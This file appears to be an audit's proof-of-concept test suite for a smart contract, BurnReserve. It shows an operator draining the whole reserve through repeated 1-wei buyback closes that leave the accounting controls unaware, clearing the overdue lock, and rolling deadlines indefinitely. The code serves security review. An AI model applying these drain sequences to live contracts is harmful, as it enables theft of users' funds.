// Adversarial review, money contracts — BurnReserve. Proof-of-concept tests: each PASSES while
// the flaw it names exists. Not part of the main suite.
const { expect } = require("chai");
const { ethers } = require("hardhat");
const { loadFixture, time } = require("@nomicfoundation/hardhat-network-helpers");

const id = (s) => ethers.id(s);
const u = (n) => ethers.parseUnits(String(n), 6);
const DAY = 86400;
const MAX_BUYBACK = u(1_000_000);
const WINDOW = 7 * DAY;
const REF = id("buyback");
const PURCHASE = id("fills");

describe("PoC / BurnReserve", function () {
  async function deploy() {
    const [admin, thief, minter, holder, bridge, guardian] = await ethers.getSigners();
    const edsd = await (await ethers.getContractFactory("EDSD")).deploy(admin.address, 0);
    await edsd.connect(admin).grantRole(await edsd.CONTROLLER_ROLE(), minter.address);
    await edsd.connect(admin).grantRole(await edsd.PAUSER_ROLE(), guardian.address);
    const edm = await (await ethers.getContractFactory("MockBridgedEDM")).deploy(bridge.address);
    const reserve = await (await ethers.getContractFactory("BurnReserve")).deploy(
      await edsd.getAddress(), await edm.getAddress(), admin.address, DAY, MAX_BUYBACK, WINDOW
    );
    await reserve.connect(admin).grantRole(await reserve.OPERATOR_ROLE(), thief.address);
    await edm.connect(thief).approve(await reserve.getAddress(), ethers.MaxUint256);
    await edsd.connect(thief).approve(await reserve.getAddress(), ethers.MaxUint256);
    let n = 0;
    const fund = async (amount) => {
      const lockId = id("lock:" + n++);
      await edsd.connect(minter).mintLocked(holder.address, lockId, amount, id("wire"));
      await edsd.connect(minter).release(lockId, [], []);
      await edsd.connect(holder).transfer(await reserve.getAddress(), amount);
    };
    return { admin, thief, bridge, guardian, edsd, edm, reserve, fund };
  }

  it("HIGH: an operator drains the WHOLE reserve (10 x maxBuybackAmount = $10M) for 10 wei of EDM, in minutes, with nothing outstanding or overdue", async function () {
    const f = await loadFixture(deploy);
    const TOTAL = MAX_BUYBACK * 10n;
    await f.fund(TOTAL);
    await f.edm.connect(f.bridge).mint(f.thief.address, 10n); // all the EDM the thief ever owns: 10 wei
    const t0 = await time.latest();

    for (let i = 0; i < 10; i++) {
      const bid = await f.reserve.connect(f.thief).openBuyback.staticCall(MAX_BUYBACK, f.thief.address, REF);
      await f.reserve.connect(f.thief).openBuyback(MAX_BUYBACK, f.thief.address, REF);
      await f.reserve.connect(f.thief).closeBuyback(bid, 1n, PURCHASE); // "bought" 1 wei of EDM for $1M
    }

    expect(await f.edsd.balanceOf(f.thief.address)).to.equal(TOTAL); // all the money
    expect(await f.edsd.balanceOf(await f.reserve.getAddress())).to.equal(0n);
    expect(await f.reserve.totalEdmBurned()).to.equal(10n); // 1e-17 EDM
    // Every control the contract has says all is well:
    expect(await f.reserve.edsdOutstanding()).to.equal(0n);
    expect(await f.reserve.totalEdsdCovered()).to.equal(TOTAL);
    expect(await f.reserve.edsdOverdue()).to.equal(0n);
    expect((await f.reserve.openBuybacks()).length).to.equal(0);
    // ... and it took far less than one buyback window (and never more than one slot of the 8).
    expect((await time.latest()) - t0).to.be.lessThan(3600);
    expect((await time.latest()) - t0).to.be.lessThan(WINDOW);
  });

  it("HIGH (same root cause): a 1-wei close also lifts the 'overdue' lock, so a late operator can keep withdrawing", async function () {
    const f = await loadFixture(deploy);
    await f.fund(MAX_BUYBACK * 3n);
    await f.edm.connect(f.bridge).mint(f.thief.address, 2n);
    await f.reserve.connect(f.thief).openBuyback(MAX_BUYBACK, f.thief.address, REF); // id 1
    await time.increase(WINDOW + 1);
    await expect(f.reserve.connect(f.thief).openBuyback(MAX_BUYBACK, f.thief.address, REF))
      .to.be.revertedWithCustomError(f.reserve, "BuybackOverdue");
    await f.reserve.connect(f.thief).closeBuyback(1, 1n, PURCHASE); // nothing was bought
    await f.reserve.connect(f.thief).openBuyback(MAX_BUYBACK, f.thief.address, REF); // and it goes on
    expect(await f.edsd.balanceOf(f.thief.address)).to.equal(MAX_BUYBACK * 2n);
  });

  it("LOW: the deadline can be rolled for ever — cancel + reopen keeps 8 x max out of the reserve across 4 windows, never overdue, zero EDM burned", async function () {
    const f = await loadFixture(deploy);
    await f.fund(MAX_BUYBACK * 8n);
    let ids = [];
    for (let i = 0; i < 8; i++) {
      ids.push(await f.reserve.connect(f.thief).openBuyback.staticCall(MAX_BUYBACK, f.thief.address, REF));
      await f.reserve.connect(f.thief).openBuyback(MAX_BUYBACK, f.thief.address, REF);
    }
    const t0 = await time.latest();
    for (let round = 0; round < 4; round++) {
      await time.increase(WINDOW - 600);
      const next = [];
      for (const bid of ids) {
        // The EDSD touches the reserve for the length of one transaction pair and leaves again.
        await f.reserve.connect(f.thief).cancelBuyback(bid, id("roll"));
        next.push(await f.reserve.connect(f.thief).openBuyback.staticCall(MAX_BUYBACK, f.thief.address, REF));
        await f.reserve.connect(f.thief).openBuyback(MAX_BUYBACK, f.thief.address, REF);
        expect(await f.reserve.edsdOverdue()).to.equal(0n);
      }
      ids = next;
    }
    expect((await time.latest()) - t0).to.be.greaterThan(3 * WINDOW);
    expect(await f.edsd.balanceOf(f.thief.address)).to.equal(MAX_BUYBACK * 8n);
    expect(await f.edsd.balanceOf(await f.reserve.getAddress())).to.equal(0n);
    expect(await f.reserve.totalEdmBurned()).to.equal(0n);
    expect((await f.reserve.overdueBuybacks()).length).to.equal(0);
  });

  it("INFO: while EDSD is paused an open buyback cannot be cancelled (its EDSD cannot come back) and it turns overdue", async function () {
    const f = await loadFixture(deploy);
    await f.fund(MAX_BUYBACK);
    await f.reserve.connect(f.thief).openBuyback(MAX_BUYBACK, f.thief.address, REF);
    await f.edsd.connect(f.guardian).pause();
    await expect(f.reserve.connect(f.thief).cancelBuyback(1, id("incident")))
      .to.be.revertedWithCustomError(f.edsd, "EnforcedPause");
    await time.increase(WINDOW + 1);
    expect(await f.reserve.isOverdue(1)).to.equal(true);
  });
});
